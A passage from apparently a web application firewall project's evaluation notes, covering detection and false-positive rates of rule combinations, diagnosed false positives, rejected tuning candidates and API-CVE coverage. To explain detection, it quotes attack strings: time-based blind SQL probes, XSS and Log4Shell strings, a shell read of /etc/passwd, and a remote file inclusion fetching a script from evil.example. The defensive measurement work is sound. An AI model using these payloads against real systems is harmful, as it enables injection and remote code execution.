  restricted (it would carry a method past the method list);
  `Content-Encoding` is no longer restricted (added after the study: the
  CRS restricts it because WAF engines cannot read a compressed body, and
  the gateway decodes one for the WAF). The LLM sites keep their narrow
  settings.

To go back to the OR, set `anomaly_threshold = 5` in the site's WAF policy
or `disable_rules = ["210008-210010"]`; explicit `allowed_methods` and
`allowed_content_types` replace the default lists (docs/gateway.md).

### The default, measured through the real rule set

`combo.py conf` writes the rule set as the gateway loads it; the three
slices were run with `SecRuleEngine DetectionOnly` and the blocking
decision read from the CRS's blocking evaluation (949110/949111), the
semantic verdicts (210004/210005) and the body-error rules. The
`crs_regression` source (the CRS's own test cases, many of them PL2–PL4
attacks) is left out of the headline and listed apart. Rates in %:

| | TPR all / `strong_construct` / `minimal_probe` | FPR `benign_hard` / `benign_full` | `wamm` | `openappsec_malicious` | `modsec30d` | `crs_regression` |
| --- | --- | --- | ---: | ---: | ---: | ---: |
| Semantic rules only | 89.00 / 93.15 / 22.28 | 0.38 / 0.37 | 94.77 | 81.04 | 85.84 | 23.25 |
| OR (before), the CRS's lists | 97.06 / 98.10 / 80.31 | 45.17 / 22.98 | 98.75 | 94.84 | 97.96 | 80.11 |
| T=7, LFI and access policy alone [C6], the CRS's lists | 96.36 / 97.62 / 76.04 | 28.97 / 12.61 | 98.27 | 94.47 | 96.63 | 52.66 |
| **Default: C3c′ with the widened lists** | **93.63 / 96.69 / 44.49** | **0.65 / 1.08** | 95.01 | 92.25 | 95.39 | 40.06 |

- With `crs_regression`, the default is 92.97% / 96.62% / 42.39% TPR at
  0.66% / 1.09% FPR.
- Other attack sources (OR → default): `hf_aiwaf` 84.41 → 70.70%,
  `nuclei_cves` 87.06 → 84.41%, `payloads_curated` 84.08 → 77.72%,
  `waftester` 94.71 → 90.31%.
- Benign by source (`benign_full`, OR → default): `openappsec_legit`
  25.89 → 0.82%, `wamm` 5.03 → 2.44%, `hf_aiwaf` 13.42 → 5.39%.
- Of the 737 `benign_full` requests the default refuses on the CRS alone,
  the rules that block alone are 920420 325 (OHTTP, Chrome UMA, protobuf),
  911100 164 (TRACE), 920450 72, 931120 57, 930120 45, 930130 36, 920440
  21, 930100 19, 930110 11, 920480 1; the semantic rules refuse 262 and
  the body-error rules 135.
- Against the OR, the default gives up 3.4 points of detection, almost all
  `minimal_probe` (80.31 → 44.49%: single-rule CRS hits such as
  `/?id=1--`, method and content-type probes), and 1.4 points of
  `strong_construct`, for 70 times fewer false positives on `benign_hard`
  and 21 times fewer on `benign_full`.
- Against the semantic rules alone it adds 4.6 points (1,374 attacks only
  the CRS refuses: LFI and restricted files (930) in 1,290, Java (944) in
  57, the access policy alone in 25, RFI (931) in 2) at +0.3 / +0.7 points
  of FPR.

Caveats: `val` is one snapshot (v1.0, salt since retired; the default on
v2.1 is [below](#the-default-on-snapshot-v21)), and
`minimal_probe` attacks carry label noise (the `text/plain` probes above).
The per-request decision is the WAF's, not the gateway's mode (a site in
`detect` mode refuses nothing).

### The default on snapshot v2.1

The study above was made on snapshot v1.0. On `val` of `20261230_v2.1`
(engine at `9ad67c6`, the same commands) the candidates come out as
follows. Rates are over every source, `crs_regression` included, as in
the table of v1.0 above; T and the labels in brackets are the same.

| Policy | TPR | `strong_construct` | `minimal_probe` | FPR `benign_hard` | FPR `benign_full` |
| --- | ---: | ---: | ---: | ---: | ---: |
| Semantic rules only (M+) | 88.31% | 92.95% | 22.29% | 0.58% | 0.61% |
| CRS only (PL1, T=5) | 59.40% | 59.95% | 51.58% | 49.11% | 24.72% |
| **OR (before)**: CRS T=5, semantic M+ blocks, incomplete +3 | 95.20% | 97.73% | 59.27% | 49.19% | 24.79% |
| Higher CRS threshold, semantic M+ blocks [C1]: T=7 | 92.31% | 96.48% | 32.99% | 22.80% | 8.93% |
| same, T=10 | 90.82% | 94.91% | 32.59% | 18.48% | 7.43% |
| same, T=15 | 89.22% | 93.65% | 26.13% | 6.88% | 3.43% |
| same, T=20 | 88.63% | 93.19% | 23.62% | 4.41% | 2.43% |
| One score [C2]: Medium +5, High +10, T=10 | 89.30% | 93.35% | 31.76% | 18.48% | 7.42% |
| same, Medium +10, High +15, T=15 | 87.70% | 92.09% | 25.30% | 6.87% | 3.43% |
| same, Medium +15, High +20, T=20 | 87.11% | 91.63% | 22.78% | 4.40% | 2.42% |
| 932–934/941/942 log only, T=5 [C3a] | 93.61% | 96.55% | 51.73% | 26.74% | 14.37% |
| 920420, 911100 log only, T=5 [C3b] | 94.88% | 97.69% | 55.03% | 31.64% | 16.61% |
| C3a's and the protocol families log only, T=5 [C3c] | 92.80% | 96.28% | 43.39% | 0.83% | 0.80% |
| As C3c, the access-policy rules still blocking alone [C3c′] | 93.15% | 96.33% | 47.83% | 26.31% | 12.23% |
| Agreement [C4] | 93.61% | 96.55% | 51.73% | 26.74% | 14.37% |
| T=7, the LFI rules (930) block alone [C5] | 93.83% | 97.08% | 47.68% | 22.80% | 8.96% |
| T=7, the LFI rules and the access policy block alone [C6] | 94.12% | 97.09% | 51.87% | 36.86% | 16.03% |

The candidates keep their order: the OR still refuses about a quarter of
`benign_full`, and the default's layering keeps most of the OR's
`strong_construct` detection at a fraction of its false positives.

The default through the real rule set, `crs_regression` left out as in
[the v1.0 measurement](#the-default-measured-through-the-real-rule-set)
(rates in %):

| Snapshot | TPR all / `strong_construct` / `minimal_probe` | FPR `benign_hard` / `benign_full` |
| --- | --- | --- |
| v1.0, as measured for the study | 93.63 / 96.69 / 44.49 | 0.65 / 1.08 |
| v1.0, every body judged whole | 93.63 / 96.69 / 44.49 | 0.63 / 1.07 |
| v2.1 | 93.41 / 96.38 / 44.65 | 1.02 / 1.49 |
| **v2.1, after the false-positive fixes ([below](#where-the-defaults-false-positives-on-v21-came-from-and-what-was-fixed); `waf_verdicts`)** | **93.40 / 96.38 / 44.59** | **0.82 / 1.39** |

- The second row corrects the first: `combo_dump` cut request bodies at
  256 KiB, and a cut JSON body is a parse error (rule 200002) that the
  request never had. It now judges every body whole; on v2.1, whose `val`
  has more large bodies (223 over 256 KiB in `benign_full`), the cut
  would have added about 110 false positives to `benign_full`.
- Detection hardly moved (-0.2 points). The false positives rose by
  0.4 points on both benign slices. Of the 1,585 `benign_full` requests
  the default refuses, the semantic rules refuse 403 (v1.0: 265; 157 of
  them are `wafi_hard_benign`, a source v1.0 did not have), the body-error
  rules 234 (118) and the rules that block alone 948 (736): 920420 436
  (325), 911100 158 (164), 931120 90 (57), 920450 69 (72), 920480 57 (1),
  the LFI rules 930100–930130 148 (111), 920440 26 (21), 944150 1.
- By source (`benign_full`, v1.0 → v2.1): `openappsec_legit` 0.81 →
  1.08%, `wamm` 2.44 → 3.18%, `hf_aiwaf` 5.39 → 6.42%; `wafi_hard_benign`
  59.70% (new). Attacks: `wamm` 95.01 → 94.19%, `openappsec_malicious`
  92.25 → 93.04%, `modsec30d` 95.39 → 95.39%, `nuclei_cves` 84.41 →
  89.51%, `payloads_curated` 77.72 → 80.69%, `waftester` 90.31 → 81.22%,
  `hf_aiwaf` 70.70 → 69.33%; new: `nuclei_vulns` 83.53%,
  `wafi_evasion_synth` 79.69%.
- The sources are the same kinds of traffic, but other sites and days
  (the new split salt), so a rate on one source can move by a fraction of
  a point between snapshots without any change in the WAF.

### Where the default's false positives on v2.1 came from, and what was fixed

The rise on v2.1 was diagnosed request by request on the benign slices of
`val` (and `eval_temporal/benign_full`): for each request the default
refused, which rule refused it, on which variable and value, grouped by
cause. The verdicts come from the regression check's measurement
(`waf_verdicts`, [below](#the-detection-regression-check)); the rule,
variable and matched value from the messages of the same rule set
(`combo.py conf`). `train` and `locked_holdout` were not read.

Of the 1,596 `benign_full` requests the default refused before the fixes
(the regression check counts `crs_regression` too, so this is 11 more
than the 1,585 above), the causes were (a request can have several):

| Cause | Requests | What the requests are |
| --- | ---: | --- |
| 920420, content type not in the list | 466 | Chrome usage statistics (`application/vnd.chrome.uma`) 123, Oblivious HTTP (`message/ohttp-req`) 112, protobuf (`application/x-protobuf` and spellings) 126, the misspelt `url-encoded` 57 (one site, on GET requests without a body), `text/ping` 15, CSV, JavaScript, octet streams |
| 200002, a body the parser could not read | 202 | multipart bodies whose Content-Type has no boundary (protobuf sent as `multipart/form-data`, one vendor) 93; JSON bodies that are not UTF-8 (Latin-1 bytes in bodies browsers send as UTF-8) about 60; gzip-compressed JSON 47 |
| semantic rules, SQL and shell | 289 | `wafi_hard_benign` prose ending in a revision tag, `(rev 3)`, read as a subshell running `rev` (about 100); scanner requests labelled normal in `wamm`, mostly time-based SQL probes (`/blog" / sleep(15) / "/...`; 132 with the other semantic findings of that source); binary bodies parsed as forms (38) |
| 911100, method TRACE | 159 | one test site of `wamm` |
| 920450, restricted header | 117 | `X-HTTP-Method-Override` 69 (56 from Chrome's Safe Browsing client), `Content-Encoding` 48 |
| 931120, URL ending in `?` | 90 | analytics beacons whose page-location argument is a URL ending in `?` |
| the LFI rules 930100–930130 | 172 | `config.json` and `/../` in telemetry values, files named `config.json` or `.env` |
| semantic rules, SSRF and XSS | 71 | a CSP report whose `blocked-uri` is `wss://127.0.0.1:...` (32); recorded HTML with `</script>` in session-replay bodies; a triply URL-encoded `javascript:` link |
| 920480, charset | 57 | `charset=gzip+enc` (one vendor) |
| 200003, multipart that backends read differently | 37 | `hf_aiwaf` multipart bodies with bare LF line endings |

Three causes were wrong in general and were fixed (each with a unit test
for the false positive and one that the attack class it could hide is
still caught):

1. **A `(` after a word is no subshell** (`wafi-semantic`, shell
   analyser). `notes (rev 3)` is a syntax error in every POSIX shell
   (bash: "syntax error near unexpected token `('"), so nothing in the
   group runs there; the analyser restarted after the error as if the
   value began at the `(`, and judged `rev 3` a command chain (High).
   Only PowerShell runs such a group, as an argument expression, so a
   command inside one now counts only if PowerShell can run it: commands
   no stock Windows has (`rev`, `sed`, `grep`, `tac`, ...) are dropped
   there, while `cat`, `rm`, `curl`, `whoami` and every group a shell
   opens (at the start, after a separator or `if`/`then`/`do`, glued to
   the word) are judged as before. The same holds after a closed group
   (`print('ok') (rev 6)`) and where a redirection's target must be
   (`</p> (rev 11)`).
2. **`text/ping` is accepted** on proxy sites: browsers send `<a ping>`
   hyperlink-auditing requests (HTML Living Standard) as POST with this
   type and the body `PING` to the URL the page names. The body is
   inspected like `text/plain`.
3. **`Content-Encoding` is no longer a restricted header** on proxy
   sites. The CRS restricts it because WAF engines cannot read a
   compressed body; the gateway decodes gzip, deflate, br and zstd bodies
   for the WAF (and refuses other codings and corrupt streams), so the
   header refused every compressed request without the body being
   judged. The regression check's measurement now decodes bodies as the
   proxy does. Most compressed bodies in the dataset are cut short (three
   bytes of a gzip header), which the proxy refuses as corrupt, so this
   frees only 3 requests here.

| Slice | Before | After |
| --- | ---: | ---: |
| `val/attacks_in_scope` TPR | 92.816% | 92.810% |
| `strong_construct` | 96.282% | 96.275% |
| `minimal_probe` | 43.491% | 43.491% |
| `val/benign_hard` FPR | 1.017% (348) | 0.821% (281) |
| `api` / `cookies` / `prose` | 0.688 / 0.554 / 3.960% | 0.688 / 0.554 / 2.371% |
| `val/benign_full` FPR | 1.498% (1,596) | 1.402% (1,494) |
| `eval_temporal/attacks_in_scope` TPR | 77.259% | 77.259% |
| `eval_temporal/benign_full` FPR | 60.215% (112) | 24.731% (46) |
| `api_security/cves_api_security` TPR (as then measured; now gated as `cves_api_security_temporal`, 8.664% before and after) | 12.123% | 12.123% |

(Every source counted, as the regression check counts. Without
`crs_regression`, as in the table above: 93.40 / 96.38 / 44.59% TPR,
0.82 / 1.39% FPR.) The two attacks no longer refused were refused only
because they carried `Content-Encoding`: a scanner's time-based SQL probe
in the URL path (`.../139.0.4'(select*from(select(sleep(20)))a)'/...`),
and a record without a payload. The probe forms no SQL in any context the
value can land in: after the quote that closes the application's string,
a parenthesis cannot follow a string literal (in every dialect a syntax
error), and in a numeric or bare context the quotes make the subquery a
string. The semantic rules report the forms that do run, with an operator
between the string and the subquery (`'+(select*from(select(sleep(20)))a)+'`,
`'XOR(...)XOR'`, `'and(...)--`, all High, in a path segment too), and the
CRS's 942160 still scores and logs it. `wafi_hard_benign` went from
59.70% to 27.76% of its `benign_full` requests.

The probe is now refused all the same (2026-12-31). It does not run as
written, but it is what Burp Suite's active scan sends to find a
time-based blind injection, and a request carrying it is hostile. The SQL
analyser reads a parenthesised group glued to the quote that closes the
application's string as an expression of its own, and reports it as
Medium `sql.subquery_probe` when it holds a subquery calling a dangerous
function (a delay such as `sleep`, `pg_sleep`, `benchmark` or
`dbms_lock.sleep`, a file read, an error-based extractor such as
`extractvalue`); docs/waf/semantic-engine.md, §2.3. The rule follows from
the probe's structure, not from the record: it catches the same probe in
a path segment, a query value, a header, a cookie and a JSON key or value.
On the regression check (every source counted), against the baseline:

| Slice | Before | After |
| --- | ---: | ---: |
| `val/attacks_in_scope` TPR | 92.868% | 93.056% (+58 requests, all `wamm`: the probe in the path, `User-Agent`, `Referer` and cookies) |
| `strong_construct` / `minimal_probe` | 96.338 / 43.491% | 96.539 / 43.491% |
| `val/benign_hard` FPR, and per subtype | 0.821% | 0.821% (no request changed) |
| `val/benign_full` FPR | 1.402% | 1.402% (no request changed) |
| `eval_temporal/attacks_in_scope` TPR | 77.259% | 77.756% (+5: one CVE's proof of concept, the probe as a JSON key in a cookie) |
| `strong_construct` | 93.333% | 94.014% |
| `eval_temporal/benign_full` FPR, `api_security` TPR | 24.731%, 8.664% | unchanged |

The semantic engine alone (`scripts/waf/semantic-eval.sh`, `val`): SQL
recall at Medium and above 98.560% → 98.965% (strict single-language
`strong_construct`), all attacks 86.659% → 86.846%, and the false-positive
rates of `benign_hard` (0.371%) and `benign_full` (0.263%) unchanged.

A later change found by fuzzing the semantic engine (a forged file
header in front of a value cleared a shell finding; the cause was a gap,
not an exemption): after a quote breakout, a command substitution glued
to a word or inside a double-quoted string (``'"a`id` ``, ``x"a`id` ``) was not
read. Reading it catches 18 more `val` attacks (`openappsec_malicious`)
and no benign request: TPR 92.868% / `strong_construct` 96.338%, every
false-positive rate unchanged.

What was left, and why. Measured again on 2026-12-31 (`val/benign_full`,
1,494 refused), every cause is accepted by design, and
[gateway.md](../gateway.md#waf) shows how a site that receives such
traffic accepts it for its own scope
([decisions.md](../development/decisions.md), "The WAF"). Both of its
examples were run through the gateway's rules (`waf_verdicts --policy`) on
the requests they are for: the content-type list accepts 274 of the 301
requests with those types (the other 27 are refused by other rules, for
their content), and the exclusion on the report route accepts all 32 CSP
reports:
- **Literal attack strings in prose** (`' OR 1=1--`, `<script>alert(1)
  </script>`, `${jndi:ldap://...}`, `{{7*7}}`, `'; cat /etc/passwd'`, an
  XXE entity declaration), most of what `wafi_hard_benign` still has
  refused: the same bytes are the attack, and Log4Shell fires wherever the
  string is logged.
- **URLs pointing at loopback** in a JSON field or a CSP report: what an
  SSRF looks like; an exemption keyed on a field name is written by the
  attacker too (the engine's rule: an exemption may demote, never drop
  High).
- **Malformed bodies** (no multipart boundary, JSON that is not UTF-8,
  bare-LF multipart): refused by design (fail closed). The Latin-1 JSON
  bodies are likely an artifact of how the dataset stored them.
- **Content types and charsets of one vendor or service**
  (`vnd.chrome.uma`, `message/ohttp-req`, `url-encoded`, `gzip+enc`) and
  protobuf (opaque binary the rules cannot read): sites that take them
  add them with `allowed_content_types`.
- **TRACE** and **`X-HTTP-Method-Override`**: refused by decision (above).
- **Time-based SQL probes labelled normal** in `wamm`: attacks; a label
  error of the dataset.
- **Binary bodies parsed as forms** (SQL comment findings in protobuf or
  gzip bytes sent as `text/plain` or without a type): a body the rules
  cannot read; telling binary from text by its bytes is an exemption the
  attacker controls.
- **931120 blocking alone** (the structure of the combination was not
  changed). Measured: on `val` it is the only rule refusing 1 attack
  request and 90 `benign_full` requests (4 `benign_hard`), and none of
  `eval_temporal` or `api_security`; no other 931 rule refuses alone. Of
  the other rules that block alone, refusing alone on `val` attacks /
  `benign_full`: the LFI rules 930 614 / 57 (930130 340 / 27, 930120 61 /
  21), Java 944 72 / 0, 920420 6 / 448, 911100 0 / 159, 920450 0 / 68,
  920480 0 / 57, 920440 5 / 24. Letting 931120 score and log only was
  measured and rejected
  ([931120 keeps blocking alone](#931120-keeps-blocking-alone-2026-12-30)).

### 931120 keeps blocking alone (2026-12-30)

CRS rule 931120 ("URL payload used with trailing question mark") matches
a parameter whose value is a URL ending in `?`. Remote file inclusion
payloads end that way to cut off what the application appends to the
included path (`?page=http://evil.example/shell.txt?`), and so do
analytics beacons carrying the page's address (`dl=https://shop.example/?`)
and tracking-pixel URLs. It blocks alone in the default combination, with
the other RFI rules.

**The candidate measured:** 931120 scores and logs only (taken out of the
rules that block alone in `crs-semantic.conf`; 931100, 931110 and
931130/931131 still block alone). With the regression check on v2.1,
every source counted, against the baseline at `2533584f`:

| Slice | 931120 blocks alone | 931120 scores only |
| --- | ---: | ---: |
| `val/attacks_in_scope` TPR | 92.868% | 92.865% (1 request, a `crs_regression` probe) |
| `minimal_probe` / `strong_construct` | 43.491 / 96.338% | 43.442 / 96.338% |
| `val/benign_hard` FPR | 0.821% | 0.810% (4 requests) |
| `val/benign_full` FPR | 1.402% | 1.318% (90 requests) |
| `eval_temporal`, `api_security` | | unchanged |

**Why it was rejected (security first):** at the default paranoia level 1
931120 is the only rule that refuses the textbook inclusion of a remote
script by domain name, `?page=http://evil.example/shell.txt?`. 931100
refuses only URLs to IP addresses, 931110 only known include parameter
names, 931130 (any off-domain link) runs from paranoia level 2, and the
semantic engine has no reading of remote inclusion (an external URL in a
parameter is ordinary). Without 931120 blocking alone, that attack class
passes. The one-for-ninety trade looked cheap only because wafi-datasets
holds few remote-inclusion attacks. The test
`rfi_shapes_and_the_rules_that_refuse_them`
(`crates/wafi-core/src/security/waf_tuning.rs`) pins which rule refuses
which shape, the beacon included.

A narrower variant was measured and rejected too (2026-12-31): 931120
blocking alone only when the URL names a script or text file (`.php`,
`.txt`, `.inc`, `.sh`, ...) and only scoring for page and image URLs. It
would free 88 of the 90 `val/benign_full` false positives (0.08 points),
but the extension is the attacker's choice: the attacker's server returns
the code for any path, so `?page=http://evil.example/x?` includes it as
well as `shell.txt?` does, and the variant would be bypassed by naming the
payload without one.

### Reproducing it

```bash
# sem_eval.conf: semantic.conf recording each finding's language
sed "s/setvar:'tx.semantic_%{TX.2}=%{TX.0}',/&setvar:'tx.semlang_%{TX.1}=%{TX.2}',/" \
  crates/wafi-core/waf/semantic.conf > sem_eval.conf
python3 scripts/waf/combo.py conf --no-combination --crs-defaults --semantic sem_eval.conf > base.conf
python3 scripts/waf/combo.py conf --semantic sem_eval.conf > combo.conf
mkdir -p out
for v in base combo; do for s in attacks_in_scope benign_hard benign_full; do
  cargo run --release -p wafi-modsec --example combo_dump -- --conf $v.conf \
    --eval $WAFI_DATASETS_DIR/02_splits/val/$s.jsonl.zst > out/$v.$s.jsonl
done; done
python3 scripts/waf/combo.py table out --variant base --verify combo
```

A run of the three slices takes about 10 s on 46 threads.

## API security: what catches the API CVEs (2026-12-30)

### The question

wafi-datasets' `api_security` split is a set of proofs of concept of
published API security flaws. The default WAF refuses 8.7% of the
requests of its 2025–2026 part (the [detection regression
check](#the-detection-regression-check) gates that number), because most of the flaws are about access control:
the request is well-formed and reaches an operation without the
authentication or authorization it needs, and nothing in its syntax is an
attack. WaFi's API protection (the contract engine,
[security/api-contract.md](../security/api-contract.md)) is meant for
those. This section measures how much of the set WaFi catches with its
whole API protection, per class of flaw, in a way that says what a real
deployment would catch, and records the change that added checks needing
no contract.

An earlier measurement (in [Baseline on wafi-datasets](#baseline-on-wafi-datasets-2026-12-30)
until this section replaced it) replayed every request against the
contract of an unrelated API (orders and users) and reported 99.94%
refused, all as unknown endpoints. A contract refuses what it does not
describe, but the contract of the vulnerable product describes the
vulnerable endpoint (it is one of the product's features), so that number
is not a detection rate.

### The data, and what was looked at

`02_splits/api_security/cves_api_security.jsonl.zst` (snapshot
`20261230_v2.1`): 1,625 requests of 965 CVEs or advisories, from Nuclei's
CVE and vulnerability templates (1,565 requests; a template is often
several requests: a version check, the exploit, a check of its effect) and
a GraphQL payload set (60). Each record carries the advisory's title
(`meta.cve_name`, "Product - Flaw"), the dataset's coarse label
(`attack_class`: `auth_bypass_bac`, `shadow_exposure`, `idor_bola`,
`graphql`) and whether the CVE is in CISA's catalogue of known exploited
vulnerabilities (`is_kev`). `cves_api_security_temporal.jsonl.zst` is its
2025–2026 part: 681 requests, 398 CVEs.

The records also carry the split the dataset would put them in
(`eval_split`): 944 say `locked_holdout`, 681 `eval_temporal`. The
[holdout rule](#holdout-rule) is that `locked_holdout` is not looked at, so
for this work individual requests were read only from the 2025–2026 part
and from `train`'s out-of-scope attacks (the GraphQL, JWT, IDOR and
privilege payloads of the same payload set), and the other 944 only as
totals. The classes and the checks follow general rules stated below,
not the records; the set has no part that is neither evaluation nor
holdout to tune on. `api_cve_eval` measures `cves_api_security_temporal`
only: it stops on the first holdout record of `cves_api_security`, and on
a `locked_holdout` file given to `--benign`, whose legitimate requests
come from `val`.

### The method

**1. Each request is classed by the flaw its advisory names**
(`classify` in `crates/wafi-core/examples/api_cve_eval.rs`): the
dataset's `graphql` and `idor_bola` labels first; otherwise the first
class whose phrases the flaw part of the title contains (the product's
name, before " - ", is not read), in this order:

| Class | The advisory names | What should catch it | Requests | CVEs |
| --- | --- | --- | ---: | ---: |
| `graphql` | a GraphQL flaw (introspection, batching, depth) | the GraphQL guard | 66 | 5 |
| `injection` | SQL injection, XSS, code or command execution, path traversal, file upload | the WAF | 40 | 22 |
| `routing_desync` | path confusion, a trailing slash or space, middleware bypass, header or host spoofing | the gateway normalising the path and replacing forwarding headers; authentication on the operation | 32 | 17 |
| `ssrf` | server-side request forgery, an open proxy, DNS rebinding | the WAF's SSRF rules | 9 | 4 |
| `open_redirect` | an open redirect | the WAF, the application | 9 | 8 |
| `rate_quantity` | enumeration, brute force, batching, a predictable code | rate limits | 22 | 13 |
| `forged_credential` | a JWT signed with a hard-coded or default secret, an empty token or key, a forged signature or webhook | the gateway verifying credentials itself | 59 | 39 |
| `idor_bola` | an IDOR, an object of another user or tenant | object-level checks (`x-wafi-bind`, the BOLA tracker) and authentication | 42 | 22 |
| `exposed_resource` | a log file, a backup, a debug or actuator endpoint, an installer | a contract (an undescribed path is an unknown endpoint); the CRS's restricted files | 58 | 37 |
| `privilege_escalation` | privilege escalation, account takeover or creation, settings update | authentication on the operation; a `readOnly` role (mass assignment) | 160 | 68 |
| `bfla` | missing authorization, broken access control | authentication and the scopes a contract requires | 131 | 92 |
| `missing_authentication` | unauthenticated access, missing authentication, authentication bypass | a contract requiring authentication, the gateway verifying credentials | 526 | 325 |
| `data_exposure` | information disclosure, exposure, a leak | the response: `writeOnly` properties, sensitive-data scanning | 404 | 272 |
| `other` | none of these (or no title) | | 67 | 41 |

**2. Each request is judged as the gateway would, under two
deployments** (in the gateway's order: the checks of the request's head,
then of its body; a site in `block` mode):
- **No contract**: `[sites.<name>.api] mode = "block"` and nothing else.
  Only the checks that need no contract apply
  ([security/api-contract.md](../security/api-contract.md), **Checks
  without a contract**).
- **The product's contract**: the contract an operator documenting the
  vulnerable product's API would have, with the gateway verifying
  credentials (`require_verified_principal`, its own issuer's tokens or
  API keys). A real contract comes from the product's documentation,
  which the proofs of concept do not come with, so it is built per CVE by
  fixed rules (`product_contract` in the example):
  1. Every endpoint (method and path) the proof of concept calls is
     documented, identifiers in the path as parameters, with the query
     parameters and body media types it sends and no body schema. An
     unknown endpoint or schema drift is therefore never credited (a real
     contract would not describe a log file or a debug endpoint, so this
     undercounts `exposed_resource`).
  2. An operation requires authentication (an OpenAPI `security`
     requirement) when the advisory's class says the flaw is reaching it
     without the authentication or authorization it needs
     (`missing_authentication`, `bfla`, `privilege_escalation`,
     `idor_bola`, `forged_credential`, `routing_desync`), unless it is
     - a public entry point: the site's root, the REST API's index, a
       static file, or a path with a segment for signing in or out,
       registration, password reset or recovery, OAuth, SSO, a token or
       session, health or version; or
     - a shared dispatcher: one endpoint serving many functions chosen by
       a parameter (WordPress's `admin-ajax.php`, `admin-post.php`,
       `xmlrpc.php`, `?rest_route=`; a script or `/` with an `action`,
       `route`, `option`, `task`, `method`, `cmd`, `op`, `controller`,
       `module`, `function` or `do` parameter; SOAP; JSON-RPC). An
       OpenAPI operation is a method and a path, so it cannot require
       authentication for one function of a dispatcher only (the numbers
       under **With selectors** describe dispatchers per action instead).
  3. The proof of concept's credentials are not credentials the gateway
     verifies: a JWT signed with a product's default secret, an empty
     token, a session cookie of the application. So a request to an
     operation requiring authentication has no verified principal.
  4. A GraphQL CVE's endpoint gets the GraphQL guard with its default
     limits, on the paths the proof of concept uses.

**3. The WAF's verdicts** come from `waf_verdicts` (the regression check's
measurement) on the same file, joined by record.

A request counts as caught when the deployment refuses it; a CVE, when
at least one of its requests is refused. A refused version check is
counted like a refused exploit, so the CVE count is an upper bound.

### Results

The numbers to compare against are on `cves_api_security_temporal` (681
requests, 398 CVEs, all `eval_temporal`), before and after the checks that
need no contract were added (`--before` leaves them out), as the share of
requests refused:

| Class | Requests | CVEs | WAF | No contract (before → after) | Product contract (before → after) | WAF or product contract (before → after) |
| --- | ---: | ---: | ---: | ---: | ---: | ---: |
| `missing_authentication` | 260 | 148 | 11.9% | 0.0% → 0.4% | 51.5% → 51.9% | 60.0% → 60.4% |
| `data_exposure` | 102 | 69 | 4.9% | 0.0% | 0.0% | 4.9% |
| `privilege_escalation` | 82 | 36 | 3.7% | 0.0% → 3.7% | 36.6% → 40.2% | 37.8% → 41.5% |
| `forged_credential` | 48 | 29 | 4.2% | 0.0% | 77.1% | 77.1% |
| `bfla` | 44 | 30 | 0.0% | 0.0% | 63.6% | 63.6% |
| `routing_desync` | 32 | 17 | 3.1% | 0.0% → 6.2% | 71.9% | 71.9% |
| `exposed_resource` | 31 | 24 | 19.4% | 0.0% | 0.0% | 19.4% |
| `idor_bola` | 30 | 16 | 0.0% | 0.0% | 63.3% | 63.3% |
| `injection` | 23 | 12 | 17.4% | 0.0% | 0.0% | 17.4% |
| `ssrf` | 9 | 4 | 33.3% | 0.0% → 22.2% | 22.2% | 33.3% |
| `rate_quantity` | 8 | 4 | 0.0% | 0.0% | 0.0% | 0.0% |
| `graphql` | 5 | 3 | 0.0% | 0.0% | 40.0% | 40.0% |
| `open_redirect` | 5 | 4 | 80.0% | 0.0% | 0.0% | 80.0% |
| `other` | 2 | 2 | 0.0% | 0.0% | 0.0% | 0.0% |
| **all** | 681 | 398 | 8.7% | 0.0% → 1.2% | 40.4% → 41.0% | 46.7% → 47.3% |

| CVEs with a request refused (of 398) | Before | After |
| --- | ---: | ---: |
| WAF | 36 | 36 |
| No contract | 0 | 7 |
| Product contract | 182 | 186 |
| WAF or product contract | 203 | 207 |

What refuses them under the product's contract (after): `auth_violation`
269 requests, `trusted_header_spoofing` 5, `anonymous_privilege_write` 3,
the GraphQL guard 2. Of the requests in CISA's catalogue of known
exploited vulnerabilities, it refuses 31 of 75. Without a contract:
`trusted_header_spoofing` 5, `anonymous_privilege_write` 3.

**Where the product's contract passes access-control flaws.** Of the 496
requests of the six classes whose operations it makes require
authentication, it refuses 271 as unauthenticated (or by another check);
it passes 108 (68 CVEs) because they go to a public entry point (the flaw
is in registration, sign-in or password reset, or the request is the
template's version check of a public page) and 107 (77 CVEs) because they
go to a shared dispatcher. 10 requests have a request target that is not
a path (the HTTP parser's to refuse) and are not judged. Keying a
contract's operation on a dispatcher's selecting parameter lets an
operator require authentication per action; it was the largest gap the
classification showed in the contract engine, and `x-wafi-selector` closes
half of it (below).

**With selectors (2026-12-31).** The product's contract now describes a
dispatcher with [`x-wafi-selector`](../security/api-contract.md#shared-dispatchers-x-wafi-selector):
the action the proof of concept calls requires authentication and the
others stay public (`SOAPAction`, JSON-RPC's `method`, `methodName`, or the
first of the parameters above in the query or form; one whose selector
these rules do not find stays open). The same 681 requests, engine as of
2026-12-31:

| Class | Product contract (before → with selectors) | WAF or product contract (before → with selectors) |
| --- | ---: | ---: |
| `missing_authentication` | 51.9% → 64.2% | 60.4% → 71.9% |
| `privilege_escalation` | 40.2% → 52.4% | 41.5% → 52.4% |
| `forged_credential` | 77.1% → 79.2% | 77.1% → 79.2% |
| `bfla` | 63.6% → 72.7% | 63.6% → 72.7% |
| `idor_bola` | 63.3% → 86.7% | 63.3% → 86.7% |
| **all** | 41.0% → 48.9% | 47.3% → 54.8% |

CVEs with a request refused (of 398): the product's contract 186 → 226, with
the WAF 207 → 244; known exploited vulnerabilities 31 → 35 of 75. Requests
passed because they go to a shared dispatcher fell from 107 (77 CVEs) to
53 (34 CVEs); those left name their function in ways these rules do not
read.

**The whole set, holdout records included (measured once, 2026-12-30).**
These numbers were first measured on all of `cves_api_security` (1,625
requests, 965 CVEs), before the 944 `locked_holdout` records in it were
noticed; the run is recorded in
[`locked-holdout-uses.log`](locked-holdout-uses.log), only totals were
read, and no check was designed from them. They are kept for the record,
not to be measured again: WAF 12.1%; no contract 0% → 0.7% (0 → 10
CVEs); product contract 36.9% → 37.2% (395 → 400 CVEs); WAF or product
contract 45.5% → 45.8% (471 → 476 CVEs). Per class:

| Class | Requests | CVEs | WAF | No contract (before → after) | Product contract (before → after) | WAF or product contract (before → after) |
| --- | ---: | ---: | ---: | ---: | ---: | ---: |
| `missing_authentication` | 526 | 325 | 12.9% | 0.0% → 0.4% | 59.1% → 59.5% | 64.8% → 65.2% |
| `data_exposure` | 404 | 272 | 12.9% | 0.0% | 1.2% | 13.9% |
| `privilege_escalation` | 160 | 68 | 8.1% | 0.0% → 3.1% | 40.0% → 41.9% | 45.6% → 47.5% |
| `bfla` | 131 | 92 | 8.4% | 0.0% | 64.9% | 66.4% |
